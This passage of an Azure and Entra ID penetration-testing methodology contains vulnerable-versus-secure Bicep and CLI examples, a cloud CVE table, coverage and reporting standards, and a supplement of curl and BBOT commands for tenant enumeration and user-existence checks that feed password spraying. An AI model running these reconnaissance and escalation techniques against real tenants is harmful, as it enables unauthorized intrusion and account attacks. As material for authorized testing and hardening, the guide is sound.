// SECURE — account refuses anonymous access (the current default on new accounts)
resource sa 'Microsoft.Storage/storageAccounts@2023-01-01' = {
  name: 'exampledata'
  properties: { allowBlobPublicAccess: false }        // data-plane reads require a token/SAS
}
```

**Role assignment scope** — the over-broad grant that becomes Priority 2:

```bicep
// VULNERABLE — Contributor (or Owner) at subscription scope to a broad/automation principal
resource ra 'Microsoft.Authorization/roleAssignments@2022-04-01' = {
  name: guid(subscription().id, principalId, 'b24988ac-6180-42a0-ab88-20f7382dd24c')  // Contributor
  scope: subscription()                                // blast radius = the whole subscription
  properties: { roleDefinitionId: '/subscriptions/${sub}/providers/Microsoft.Authorization/roleDefinitions/b24988ac-6180-42a0-ab88-20f7382dd24c', principalId: principalId }
}

// SECURE — least privilege, scoped to the single resource the principal actually needs
resource ra 'Microsoft.Authorization/roleAssignments@2022-04-01' = {
  name: guid(storageAccount.id, principalId, 'ba92f5b4-2d11-453d-a403-e96b0029c9fe')  // Storage Blob Data Reader
  scope: storageAccount                                // scoped to one account, read-only data plane
  properties: { roleDefinitionId: subscriptionResourceId('Microsoft.Authorization/roleDefinitions','ba92f5b4-2d11-453d-a403-e96b0029c9fe'), principalId: principalId }
}
```

**SAS tokens** — the persistence foothold of Phase 6 item (4), written loosely:

```bash
# VULNERABLE — full-permission, year-long, no stored policy to revoke, HTTP allowed
az storage container generate-sas --account-name exampledata --name backups \
  --permissions rwdl --expiry 2027-12-31 --output tsv
# rwdl = read/write/delete/list; a leaked URL is a year of data-plane control no one can revoke

# SECURE — read-only, short-lived, HTTPS-only, bound to a revocable stored access policy
az storage container policy create --account-name exampledata --container-name backups \
  --name ro-30d --permissions r --expiry "$(date -u -d '+30 days' +%Y-%m-%dT%H:%MZ)"
az storage container generate-sas --account-name exampledata --name backups \
  --policy-name ro-30d --https-only --output tsv     # delete the policy to kill every SAS under it
```

**Secrets vs. managed identity** — the pattern that removes the loot in the first place:

```bicep
// VULNERABLE — a long-lived secret parked in app settings becomes Priority 4 loot
resource app 'Microsoft.Web/sites@2023-01-01' = {
  name: 'example-api'
  properties: { siteConfig: { appSettings: [
    { name: 'SQL_CONNECTION', value: 'Server=...;User Id=sa;Password=P@ssw0rd!' }  // readable via Kudu/app-settings
  ] } }
}

// SECURE — no stored secret: the app authenticates to SQL/Key Vault with its own managed identity
resource app 'Microsoft.Web/sites@2023-01-01' = {
  name: 'example-api'
  identity: { type: 'SystemAssigned' }                 // token minted at runtime, nothing to steal at rest
  properties: { siteConfig: { appSettings: [
    { name: 'KEY_VAULT_URI', value: 'https://example-kv.vault.azure.net/' }  // a URL, not a secret
  ] } }
}
```

**Key Vault authorization model** — why Supplement A5's self-grant works:

```bicep
// VULNERABLE — access-policy mode: a Contributor can write its own policy, then read every secret
resource kv 'Microsoft.KeyVault/vaults@2023-07-01' = {
  name: 'example-kv'
  properties: { enableRbacAuthorization: false, accessPolicies: [ /* ... */ ] }
}

// SECURE — RBAC mode: access needs a role assignment (auditable, least-privilege), policies are ignored
resource kv 'Microsoft.KeyVault/vaults@2023-07-01' = {
  name: 'example-kv'
  properties: { enableRbacAuthorization: true }
}
```

Report an IaC finding the same way as a live one: the file and line, the resource it deploys, the runtime behavior it produces (cite the phase), and the one-property fix.

## Known CVE quick table (verified, current-year-weighted)

Azure differs from an installable framework in the one way that matters for this table: **there is almost never a version to fingerprint and match.** The control plane and Entra ID are a managed service — when Microsoft fixes a flaw it is fixed for every tenant at once, usually with no customer action, and frequently with no way for a hunter to tell a patched tenant from an unpatched one from the outside. So these rows are not "find the vulnerable version and exploit it." They are two things: a map of the *trust model* the methodology above exploits in its still-open forms, and a cue for what to hunt in audit logs on an assumed-breach engagement. Verify every score and status against the MSRC Security Update Guide (third-party trackers disagreed on scores and dates for most 2026 rows at the time of writing).

| CVE | Component | Technique it defines | Status for a hunter |
|---|---|---|---|
| CVE-2025-55241 (CVSS 10.0) | Legacy Azure AD Graph (`graph.windows.net`) | **Actor tokens:** an undocumented service-to-service impersonation token, minted in the attacker's own tenant, has its tenant ID swapped and (with a victim's `netId`) impersonates any user — up to Global Admin — in *any other tenant*. The deprecated Graph API failed to validate the originating tenant and had no API-level logging, so the whole chain was invisible in the victim tenant. | **Closed.** Prod fix 2025-07-17, CVE issued 2025-09-04, Azure AD Graph retired 2025-08-31. The enduring lesson: a token's `tid` is a claim, not a boundary — and deprecated APIs are where validation rots. |
| CVE-2026-69836 (CVSS 10.0) | Entra ID | Deserialization of untrusted data → unauthenticated remote code execution over the network. Reported fixed service-side (Aug 2026 bulletin). | Service-side; nothing to exploit on a patched tenant. On assumed-breach, correlate with the bulletin window. |
| CVE-2026-69851 (CVSS 9.9) | Entra ID / Azure AD | SSRF by an authenticated attacker → privilege escalation — the same "a cloud service fetches a URL for you" class the SSRF→IMDS pair exploits, one layer up in Microsoft's own service. | Service-side. Illustrates that the SSRF-to-token-mint pattern is structural, not app-specific. |
| CVE-2026-50481 (CVSS 9.9) | Entra ID | Elevation of privilege; Microsoft marks it "no customer action" — a defect in the operated service, not installed software. | Service-side; log-review only. |
| CVE-2026-83941 | Entra ID | Missing authorization → privilege elevation. Suggested response is reviewing audit logs for unexpected role assignments and new app consents. | Service-side. The remediation *is* a detection hunt — unexpected role assignments / consents. |
| CVE-2026-23663 (~High 7.5) | Azure Entra ID | Improper privilege management → network privilege escalation (May 2026). | Service-side. |

Older Azure "CVEs" that a methodology would reach for are not CVEs at all — `elevateAccess` (the Global-Admin→UAA bridge, Phase 5) is a *documented feature* on a 2016 API version, and the context-file replay, IMDS mint, and run-command paths are design properties, not patched bugs. That is the point: Azure's highest-value techniques are configuration and trust-model abuse, which no patch closes. Two verify-before-report traps specific to this space: (1) many 2026 Entra advisories carry "Customer action required: None" — do not report them as something the *customer* must patch or as something you can demonstrate against their tenant; frame them as log-review items. (2) Third-party trackers and vendor blogs assigned conflicting CVSS scores and fix dates to the August-2026 Entra batch; the MSRC Security Update Guide entry is authoritative — gate on it when a blog and MSRC disagree.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it. Frame coverage as claims you actively tried to *disprove*: a claim you attacked and could not break is evidence; a checklist you ticked is not. For each, record the method, the exact calls, the result — and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The stolen identity holds more scope than its named role suggests | `az role assignment list --assignee <id> --all` and every escalation attempt (UAA→Owner, `elevateAccess`, app-credential add, group add) are blocked by the identity's actual permissions |
| A compute foothold mints an identity token | the IMDS / `IDENTITY_ENDPOINT` token call returns no token (400 `Identity not found`) or a token with no usable resource audience — and no resource call with it succeeds |
| A URL-fetch primitive reaches the metadata service | link-local/metadata addresses are refused after DNS resolution; no token is minted through the fetcher |
| A directory-only compromise stays directory-only | the account is not a Global Admin, so `POST .../elevateAccess` is denied and no RBAC bridge to the subscriptions exists |
| Resource stores hand out secrets to this identity | Key Vault (both RBAC and policy modes), Automation variables/runbooks, App Config, storage keys, Function app settings each deny the stolen identity |
| Storage exposes data anonymously | `?restype=container&comp=list` and known-blob GETs on every discovered `*.blob.core.windows.net` account return `AuthenticationFailed`/400, not a listing or object |
| A hybrid bridge turns the foothold into cross-domain control | the AD Connect sync account and `AZUREADSSOACC$` are not reachable from the foothold, and PHS/Seamless SSO are not deployed |

The claims you can rarely close from outside are service-side: whether the tenant was exposed to a since-patched cloud CVE (CVE table) is not externally observable — name it as an assumed-breach log-review item on the customer, not a property you proved about the tenant.

## Evidence and reporting

Every finding ends with proof, not a capability claim. The Azure-specific standard:

- **A token is not impact; a resource call is.** Capture the minted/replayed token with its signature truncated, then one authorized call that used it (a named Key Vault secret GET, a `listKeys` response, a single Run Command `whoami`). Decode the JWT offline and report `oid`/`appid`/`aud`/`tid` so the triager sees exactly which identity and audience.
- **Capture the request *and* the response**, with `api-version` visible — it is mandatory on every ARM/IMDS call and its absence is the most common reason a PoC "doesn't reproduce" for the triager.
- **Redact at the point of capture.** Secret values, full tokens, connection strings, customer data in blobs — prove access with a name/version/listing, never by exfiltrating the value. Pull the minimum the proof needs.
- **State changes are gated and logged.** For any escalation or persistence proof (role assignment, `elevateAccess`, new SP/user/webhook/SAS), record that you made exactly one, that it is audit-logged (and which detection fires), and that you removed it — and name any residue cleanup could not remove.
- **Map to the program's rubric:** cross-tenant/cross-subscription control — Critical; identity-token theft or one-command escalation — Critical/High; secret disclosure — High; anonymous storage exposure — Medium/High; tenant recon and info disclosure — Low/Info amplifiers.

## References

Primary / vendor sources anchoring the load-bearing claims (endpoint shapes, headers, defaults, role semantics):

- Azure Instance Metadata Service (link-local `169.254.169.254`, in-VM-only, `Metadata: true` + mandatory `api-version`) — https://learn.microsoft.com/azure/virtual-machines/instance-metadata-service
- Managed identity token acquisition from a VM (IMDS `identity/oauth2/token`, `resource=` audiences) — https://learn.microsoft.com/entra/identity/managed-identities-azure-resources/how-to-use-vm-token
- App Service / Functions managed identity (`IDENTITY_ENDPOINT` / `X-IDENTITY-HEADER`, not IMDS) — https://learn.microsoft.com/azure/app-service/overview-managed-identity
- Run Command via the VM agent (elevated by default, `RunPowerShellScript`/`RunShellScript`, 4 KiB output cap) — https://learn.microsoft.com/azure/virtual-machines/windows/run-command and https://learn.microsoft.com/azure/virtual-machines/linux/run-command
- Azure RBAC built-in roles (Owner / Contributor / User Access Administrator / Reader semantics, role definition IDs) — https://learn.microsoft.com/azure/role-based-access-control/built-in-roles
- Elevate access to manage all subscriptions (`elevateAccess`, Global Admin → UAA at root `/`, audit-logged, per-user) — https://learn.microsoft.com/azure/role-based-access-control/elevate-access-global-admin
- Anonymous read access to blobs (`allowBlobPublicAccess` account gate + container `publicAccess` level; prohibited by default on new accounts) — https://learn.microsoft.com/azure/storage/blobs/anonymous-read-access-configure
- VM user data (base64, ≤64 KiB, unencrypted, IMDS-retrievable, `$expand=userData`) — https://learn.microsoft.com/azure/virtual-machines/user-data
- AADSTS error codes (the spray oracle) — https://learn.microsoft.com/entra/identity-platform/reference-error-codes

CVE / technique sources consulted for the current-year table (secondary coverage where noted; verify scores and status against MSRC):

- Dirk-jan Mollema, "One Token to rule them all — obtaining Global Admin in every Entra ID tenant via Actor tokens" (CVE-2025-55241 primary technical write-up) — https://dirkjanm.io/obtaining-global-admin-in-every-entra-id-tenant-with-actor-tokens/
- Cloud Security Alliance, Microsoft Entra ID Actor-token vulnerability analysis (CVE-2025-55241) — https://cloudsecurityalliance.org/articles/microsoft-entra-id-vulnerability-the-discovery-that-shook-identity-security
- The Hacker News, "Microsoft Patches Critical Entra ID Vulnerability" (CVE-2025-55241, CVSS 10.0, patch 2025-09-04) — https://thehackernews.com/2025/09/microsoft-patches-critical-entra-id.html
- NFLO knowledge base, August 2026 Microsoft cloud bulletin (CVE-2026-69836 deserialization RCE, CVE-2026-69851 SSRF→EoP; service-side) — https://nflo.tech/knowledge-base/2026-08-21-cve-2026-69836-en/
- SentinelOne vulnerability database, 2026 Entra ID elevation-of-privilege entries (CVE-2026-50481, CVE-2026-23663) — https://www.sentinelone.com/vulnerability-database/
- Microsoft Security Update Guide (authoritative MSRC advisory source; gate on this when trackers disagree) — https://msrc.microsoft.com/update-guide

Upstream methodology sources (rewritten with attribution; function sets verified against repo master) remain as named in the frontmatter `provenance`: six2dez/pentest-book, dafthack/CloudPentestCheatsheets, NetSPI/MicroBurst, hausec/PowerZure.

## Supplement (2026-12-21) — M365 tenant enumeration after the Autodiscover patch (MC1081538), additions-only

Diff verdict: the report documents the MC1081538 Autodiscover SOAP endpoint change and its impact on tenant-domain enumeration tooling, then maps the surviving unauthenticated routes. Patch history parent-verified against mc.merill.net/message/MC1081538 and Microsoft Tech Community post 4410095. Surviving routes verified against the Sprocket Security write-up (sprocketsecurity.com/blog/tenant-enumeration-is-back, accessed 2026-12-21), azmap.dev site and live API test (accessed 2026-12-21), BBOT issue #2542 and module docs (accessed 2026-12-21), and the Microsoft OpenID/GetCredentialType/UserRealm endpoints already documented in Phase 1. Dropped: the report's claim that azmap now combines DKIM lookups, MX brute-force and Graph API — the Sprocket article does not describe azmap's internal technique and these methods are unsourced.

**B1. The patched Autodiscover route.** MC1081538, published 2025-05-23 with rollout late June–late August 2025: Microsoft patched the Exchange Online Get-FederationInformation cmdlet and the Autodiscover SOAP endpoint to return only the domains explicitly passed in the request, killing the tenant-wide federated-domain listing that enumeration tools relied on. Tools that broke: succ (called the SOAP endpoint directly), onedrive_user_enum (lost the tenant name it needed for SharePoint URL patterns), offensive_azure, and AADInternals' public web-based tenant lookup page (taken down by its author after heavy use). The technique is dead; the routes below replace it. Parent-verified: mc.merill.net/message/MC1081538, Microsoft Tech Community post 4410095. Broken tools confirmed: Sprocket Security write-up (accessed 2026-12-21).

**B2. Surviving route: azmap.dev — unauthenticated third-party relay (extends Phase 1 / Priority 11).** A free API on Cloudflare Workers built by the Sprocket Security team, wrapping multiple Microsoft enumeration endpoints behind a single call.

```bash
# azmap.dev — domain-to-tenant lookup with sister-domain discovery
curl -s 'https://azmap.dev/api/tenant?domain=example.com' | python3 -I -m json.tool
# -> {"tenant_id": "...", "tenant_name": "...", "brand_name": "...",
#     "related_count": N, "related_domains": ["example.com", "example.onmicrosoft.com", ...]}

# reverse lookup by tenant ID
curl -s 'https://azmap.dev/api/tenant?tenant_id=72f988bf-86f1-41af-91ab-2d7cd011db47' | python3 -I -m json.tool
# -> tenant information and associated domains
```

Caveats: third-party relay — requests traverse Sprocket's infrastructure before reaching Microsoft (document the relay in reports; scope-discipline line in most programs). Rate-limited to 100,000 requests per day on Cloudflare's free tier — cache results, never loop. The authors describe it as a stopgap expected to be patched. Verified: API endpoint shape and response fields (azmap.dev site, accessed 2026-12-21; live API test against microsoft.com returned tenant_id, tenant_name, brand_name, related_domains; Sprocket Security article, accessed 2026-12-21).

**B3. Surviving route: BBOT azure_tenant module (extends Phase 1).** BBOT's azure_tenant module was rewritten after MC1081538 broke its original GetFederationInformation backend (issue #2542, opened 2025-07-24, closed as completed 2026-06-09). The rewritten module queries azmap.dev, the ODC federation provider API, OpenID discovery, GetCredentialType, and UserRealm v2 — none of which MC1081538 affects. No API key required; flags: passive, safe, subdomain-enum.

```bash
# BBOT — run the azure_tenant module against a target domain
bbot -t example.com -m azure_tenant
# -> discovers tenant_id, tenant_name, and sister domains via multiple fallback APIs
# produces AZURE_TENANT, DNS_NAME, and FINDING events
```

Verified: module rewrite and API list (BBOT issue #2542 maintainer comment, accessed 2026-12-21); module flags and event types (blacklanternsecurity.com/bbot/Stable/modules/list_of_modules/, accessed 2026-12-21).

**B4. Surviving route: per-domain OpenID and credential-type endpoints — direct-to-Microsoft (extends Phase 1).** These Microsoft-hosted endpoints return tenant IDs directly with no intermediary and no patch exposure. Phase 1 already documents `.well-known/openid-configuration` and `getuserrealm.srf`; this supplement notes that they remain unaffected by MC1081538 and serve as the foundation the tool rewrites (BBOT, azmap) fall back on.

```bash
# OpenID discovery — tenant_id in the issuer field (documented in Phase 1)
curl -s 'https://login.microsoftonline.com/example.com/v2.0/.well-known/openid-configuration' | \
  python3 -I -c "import sys,json; print(json.load(sys.stdin)['issuer'])"
# -> https://login.microsoftonline.com/72f988bf-86f1-41af-91ab-2d7cd011db47/v2.0

# GetCredentialType — user-existence oracle and tenant metadata
curl -s -X POST 'https://login.microsoftonline.com/common/GetCredentialType' \
  -H 'Content-Type: application/json' -d '{"username":"admin@example.com"}'
# -> {"IfExistsResult":0,...}  (0 = user exists, 1 = does not exist)
# also returns credential type, federation metadata, and tenant branding hints
# same endpoint Phase 2A spray tooling parses — enumeration feeds targeting
```

**B5. Scope framing.** Tenant-domain enumeration is unauthenticated information disclosure across a trust boundary: discovering that a target's tenant also hosts test tenants, acquired organizations, forgotten subdomains, or shadow IT domains. Report-grade impact depends on what the extra domains expose — each is expanded attack surface for Phase 2 spray and Phase 1C storage/subdomain enumeration. One caution: enumerating tenant domains is typically in scope; harvesting user lists from discovered domains crosses into data-protection territory in most programs. Document the enumeration as reconnaissance feeding downstream phases, not as a standalone finding unless the exposure itself reveals sensitive organizational structure.
